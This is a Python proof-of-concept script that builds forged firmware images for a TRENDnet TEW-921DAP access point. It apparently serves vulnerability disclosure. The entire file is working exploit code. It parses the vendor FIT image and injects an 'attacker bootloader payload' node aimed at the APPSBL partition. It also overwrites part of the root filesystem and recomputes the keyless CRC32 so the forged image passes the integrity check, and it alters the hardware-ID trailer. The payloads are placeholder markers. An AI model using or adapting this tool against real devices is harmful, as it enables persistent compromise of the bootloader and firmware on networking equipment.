#!/usr/bin/env python3
"""PoC image crafter for TRENDnet TEW-921DAP 2.17B02 (B14-17) - no key, no secret needed.

Reads the vendor FIT image (read-only) and writes derived images into <out_dir>:

  fit_structure.txt     listing of the FIT (nodes, properties, inline data offsets)
  evil_fit.bin          vendor image + one extra image node "u-boot-poc" holding an
                        attacker payload; only a CRC32 (public, keyless) is computed for it.
                        /lib/upgrade/platform.sh flash_section() maps "u-boot*" -> 0:APPSBL.
  tampered.bin          vendor image with 64 KiB of the ubi (rootfs) payload replaced by a
                        marker and the CRC32 of that section recomputed
  tampered_nocrc.bin    same payload change, CRC32 left stale (shows what dumpimage -c checks)
  badhwid.bin           vendor image with the last character of the hwid trailer changed

usage: python3 -I craft_images.py <vendor .bin> <out_dir>
"""
import struct
import sys
import zlib
from pathlib import Path

src, out = Path(sys.argv[1]), Path(sys.argv[2])
out.mkdir(parents=True, exist_ok=True)
d = bytearray(src.read_bytes())
FDT_BEGIN_NODE, FDT_END_NODE, FDT_PROP, FDT_NOP, FDT_END = 1, 2, 3, 4, 9

(magic, totalsize, off_struct, off_strings, off_rsv, version, last_comp,
 boot_cpu, size_strings, size_struct) = struct.unpack('>10I', d[:40])
assert magic == 0xD00DFEED, 'not a FIT image'

# ---- parse the structure block -------------------------------------------------------
pos, depth, lines, images, name_off = off_struct, 0, [], {}, {}
path, child_ends = [], []
strtab = bytes(d[off_strings:off_strings + size_strings])
while True:
    tok_pos = pos
    tok = struct.unpack('>I', d[pos:pos + 4])[0]
    pos += 4
    if tok == FDT_BEGIN_NODE:
        end = d.index(b'\0', pos)
        path.append(bytes(d[pos:end]).decode())
        depth += 1
        lines.append(f'{"  " * (depth - 1)}{path[-1] or "/"} {{')
        pos = (end + 4) & ~3
    elif tok == FDT_PROP:
        ln, nameoff = struct.unpack('>II', d[pos:pos + 8])
        nm = strtab[nameoff:strtab.index(b'\0', nameoff)].decode()
        name_off.setdefault(nm, nameoff)
        val = bytes(d[pos + 8:pos + 8 + ln])
        if nm == 'data' and len(path) == 3 and path[1] == 'images':
            images[path[2]] = {'file_offset': pos + 8, 'size': ln}
            lines.append(f'{"  " * depth}{nm} = <inline {ln} bytes @ file 0x{pos + 8:x}>')
        elif nm == 'value' and len(path) == 4 and path[1] == 'images':
            images[path[2]]['crc32_prop_file_offset'] = pos + 8
            lines.append(f'{"  " * depth}{nm} = <0x{val.hex()}>   (property value @ file 0x{pos + 8:x})')
        elif val[-1:] == b'\0' and all(32 <= c < 127 for c in val[:-1]):
            lines.append(f'{"  " * depth}{nm} = "{val[:-1].decode()}"')
        else:
            lines.append(f'{"  " * depth}{nm} = {val.hex()}')
        pos = (pos + 8 + ln + 3) & ~3
    elif tok == FDT_END_NODE:
        if len(path) == 3 and path[1] == 'images':
            child_ends.append(tok_pos)          # END_NODE of one /images child
        lines.append(f'{"  " * (depth - 1)}}}')
        path.pop()
        depth -= 1
    elif tok == FDT_NOP:
        continue
    elif tok == FDT_END:
        break
assert pos == off_struct + size_struct, (pos, off_struct + size_struct)
hwid = bytes(d[totalsize:])
listing = ['FIT header: totalsize=0x%x off_dt_struct=0x%x off_dt_strings=0x%x size_dt_strings=0x%x version %d'
           % (totalsize, off_struct, off_strings, size_strings, version),
           'trailer appended after the FIT (outside totalsize, not covered by any hash): %r' % hwid, ''] + lines
for k, v in images.items():
    raw = bytes(d[v['file_offset']:v['file_offset'] + v['size']])
    v['stored_crc'] = struct.unpack('>I', d[v['crc32_prop_file_offset']:v['crc32_prop_file_offset'] + 4])[0]
    listing.append("image %s: data @0x%x len %d stored crc32=0x%08x zlib.crc32=0x%08x" % (
        k, v['file_offset'], v['size'], v['stored_crc'], zlib.crc32(raw)))
(out / 'fit_structure.txt').write_text('\n'.join(listing) + '\n')
print('\n'.join(listing))


def fix_crc(buf, img):
    raw = bytes(buf[img['file_offset']:img['file_offset'] + img['size']])
    struct.pack_into('>I', buf, img['crc32_prop_file_offset'], zlib.crc32(raw))


# ---- evil_fit.bin: add an attacker image node as the last child of /images -----------
MARK = b'TEW-921DAP PoC: attacker-controlled bootloader payload for partition 0:APPSBL; '
payload = (MARK * (65536 // len(MARK) + 1))[:65536]


def prop(name, val):
    return struct.pack('>III', FDT_PROP, len(val), name_off[name]) + val + b'\0' * (-len(val) % 4)


def node(name, body):
    nb = name.encode() + b'\0'
    return (struct.pack('>I', FDT_BEGIN_NODE) + nb + b'\0' * (-len(nb) % 4) + body
            + struct.pack('>I', FDT_END_NODE))


new = node('u-boot-poc',
           prop('description', b'Attacker bootloader payload (PoC)\0') +
           prop('data', payload) +
           prop('type', b'standalone\0') +
           prop('arch', b'arm\0') +
           prop('compression', b'none\0') +
           node('hash@1', prop('value', struct.pack('>I', zlib.crc32(payload))) + prop('algo', b'crc32\0')))
img_end = max(child_ends)                                   # right after the last /images child
evil = bytearray(d[:img_end + 4]) + new + bytearray(d[img_end + 4:totalsize])
struct.pack_into('>I', evil, 4, totalsize + len(new))        # totalsize
struct.pack_into('>I', evil, 12, off_strings + len(new))     # off_dt_strings
struct.pack_into('>I', evil, 36, size_struct + len(new))     # size_dt_struct
evil += hwid
(out / 'evil_fit.bin').write_bytes(evil)

# ---- tampered.bin / tampered_nocrc.bin: replace part of the ubi payload ---------------
ubi = next(v for k, v in images.items() if k.startswith('ubi-'))
off = ubi['file_offset'] + 0x800000
marker = (b'ATTACKER-CONTROLLED ROOTFS PAYLOAD - TEW-921DAP PoC - ' * 2000)[:65536]
tam = bytearray(d)
tam[off:off + len(marker)] = marker
fix_crc(tam, ubi)
(out / 'tampered.bin').write_bytes(tam)
(out / 'tampered_nocrc.bin').write_bytes(d[:off] + marker + bytes(d[off + len(marker):]))

# ---- badhwid.bin: last character of the hwid trailer changed -------------------------
bad = bytearray(d)
bad[totalsize + len(hwid) - 1] = ord('X')
(out / 'badhwid.bin').write_bytes(bad)
print('\nwrote', sorted(p.name for p in out.iterdir()), 'marker @0x%x' % off, 'evil node bytes', len(new))
